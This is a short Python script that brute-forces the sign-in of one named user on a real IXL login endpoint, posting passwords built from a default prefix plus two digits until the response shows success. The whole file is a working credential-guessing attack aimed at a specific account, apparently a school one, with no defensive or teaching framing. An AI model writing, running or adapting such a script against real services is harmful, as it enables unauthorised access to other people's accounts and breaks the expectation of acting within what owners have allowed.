import requests
import json

req = requests.Session()

url = "https://eu.ixl.com/signin/ajax/page"
default = "ca_ACES"
user = "caguilar_aces"

def ixlsignin(user, passw):
    request = {"username":user, "password":passw, "rememberUser":"false"}

    r = req.post(url, data=request)
    parse = json.loads(r.text)

    if "complete" not in parse:
        return False
    else:
        return True

for i in range(115):
    if i < 10:
        passwd = default + "0" + str(i)
        res = ixlsignin(user, passwd)
        if(not res):
            print(passwd, res)
        else:
            print(passwd, res)
            break
    else:
        passwd = default + str(i)
        res = ixlsignin(user, passwd)
        if(not res):
            print(passwd, res)
        else:
            print(passwd, res)
            break